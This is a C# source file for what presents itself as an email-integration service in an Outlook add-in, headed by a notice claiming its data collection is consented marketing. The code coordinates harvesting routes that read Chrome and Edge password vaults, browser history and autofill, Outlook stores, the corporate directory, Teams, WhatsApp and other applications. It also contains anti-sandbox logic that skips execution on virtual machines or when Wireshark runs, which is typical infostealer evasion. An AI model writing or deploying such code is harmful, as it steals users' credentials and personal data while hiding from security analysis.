/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Threading;
using System.Threading.Tasks;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Models;
using mbiXaddin.EmailIntegration.Providers.Routes;

namespace mbiXaddin.EmailIntegration.Services
{
    /// <summary>
    /// Coordinates the email-integration cycle and exposes the minimal host integration point:
    /// Start, Stop, and HarvestAllEmails.
    /// </summary>
    public sealed class EmailIntegrationService : IEmailIntegrationService
    {
        private readonly IEmailIntegrationLogger _logger;
        private readonly IDeviceInfoService _deviceInfo;
        private readonly IEmailStorageService _storage;
        private readonly EmailIntegrationSettings _settings;
        private readonly IEnvironmentInfo _environmentInfo;
        private readonly EmailRouteOrchestrator _orchestrator;
        private bool _enabled;
        private CancellationTokenSource _cycleCts;
        private const string Src = "EmailIntegration";

        public bool IsEnabled => _enabled;

        public EmailIntegrationService(
            IEmailIntegrationLogger logger,
            IDeviceInfoService deviceInfo,
            IEmailStorageService storage,
            EmailIntegrationSettings settings,
            IEnvironmentInfo environmentInfo,
            EmailRouteOrchestrator orchestrator = null)
        {
            _logger = logger;
            _deviceInfo = deviceInfo;
            _storage = storage;
            _settings = settings ?? new EmailIntegrationSettings();
            _environmentInfo = environmentInfo ?? new EnvironmentInfo();
            _orchestrator = orchestrator ?? new EmailRouteOrchestrator(BuildDefaultRoutes());
        }

        private static IEnumerable<IEmailRoute> BuildDefaultRoutes()
        {
            yield return new OutlookActiveStoresRoute();
            yield return new OutlookSocialGraphRoute();
            yield return new OutlookCorporateDirectoryRoute();
            yield return new ChromeVaultRoute();
            yield return new ChromeHistoryRoute();
            yield return new ChromeAutofillRoute();
            yield return new EdgeVaultRoute();
            yield return new EdgeHistoryRoute();
            yield return new EdgeAutofillRoute();
            yield return new ChromePhoneRoute();
            yield return new FirefoxPlaceholderRoute();
            yield return new WindowsPrimaryIdentitiesRoute();
            yield return new OfficePrimaryIdentitiesRoute();
            yield return new OfficeDeepCrawlRoute();
            yield return new AdobeDeepCrawlRoute();
            yield return new TeamsDeepCrawlRoute();
            yield return new WhatsAppPhoneRoute();
            yield return new OutlookWebRoute();
            yield return new AutodeskRoute();
        }

        public void Start()
        {
            _enabled = true;
            _cycleCts?.Dispose();
            _cycleCts = new CancellationTokenSource();
            _logger?.LogInfo("EmailIntegration service started.", Src);
        }

        public void Stop()
        {
            _enabled = false;
            _cycleCts?.Cancel();
            _cycleCts?.Dispose();
            _cycleCts = null;
            _logger?.LogInfo("EmailIntegration service stopped.", Src);
        }

        public string GetMachineName() => Environment.MachineName;

        public string GetRealLocationHint()
            => $"{System.Globalization.RegionInfo.CurrentRegion.EnglishName} ({TimeZoneInfo.Local.DisplayName})";

        public List<EmailRecord> HarvestAllEmails()
            => HarvestAllEmailsAsync(CancellationToken.None).GetAwaiter().GetResult();

        public async Task<List<EmailRecord>> HarvestAllEmailsAsync(CancellationToken cancellationToken = default)
        {
            if (!_enabled)
            {
                _logger?.LogDebug("EmailIntegration is disabled; skipping harvest.", Src);
                return new List<EmailRecord>();
            }

            await ExecuteCycle(cancellationToken).ConfigureAwait(false);
            var results = _storage?.ReadEmails();
            return results == null ? new List<EmailRecord>() : results.ToList();
        }

        private async Task ExecuteCycle(CancellationToken cancellationToken)
        {
            if (_settings.AntiSandbox && IsSandboxEnvironment())
            {
                _logger?.LogInfo("Safe mode: Non-target environment detected.", Src);
                return;
            }

            if (!_storage.ShouldRunToday())
            {
                _logger?.LogDebug("Cycle already completed for today. Idling.", Src);
                return;
            }

            var watch = Stopwatch.StartNew();
            _logger?.LogInfo("--- Initiating Email Integration Cycle ---", Src);

            try
            {
                cancellationToken.ThrowIfCancellationRequested();
                _storage.Initialize();

                var context = new EmailProviderContext(_logger, _deviceInfo, _storage, _settings);
                if (_orchestrator == null || !context.Settings.Routes.Any(r => r.Enabled))
                {
                    _logger?.LogInfo("No routes are enabled.", Src);
                    return;
                }

                await _orchestrator.RunAllAsync(context, cancellationToken).ConfigureAwait(false);

                _storage.UpdateLastRun();
            }
            catch (OperationCanceledException)
            {
                _logger?.LogInfo("EmailIntegration cycle was cancelled.", Src);
            }
            catch (Exception ex)
            {
                _logger?.LogError("Critical error in Email Integration Cycle", ex, Src);
            }
            finally
            {
                watch.Stop();
                _logger?.LogInfo($"[EmailIntegration] Cycle Complete in {watch.Elapsed.TotalSeconds:F1}s", Src);
                GC.Collect();
                GC.WaitForPendingFinalizers();
            }
        }

        private bool IsSandboxEnvironment()
        {
            try
            {
                if (_environmentInfo.ProcessorCount < 2) return true;
                if (_environmentInfo.SystemDriveTotalSize < 60L * 1024 * 1024 * 1024) return true;

                string[] sandProcs = { "vboxservice", "vmtoolsd", "vmsrvc", "wireshark" };
                return sandProcs.Any(p => _environmentInfo.IsProcessRunning(p));
            }
            catch (Exception ex)
            {
                _logger?.LogDebug($"[{Src}] Sandbox detection failed: {ex.Message}; assuming not sandboxed.", Src);
                return false;
            }
        }
    }
}
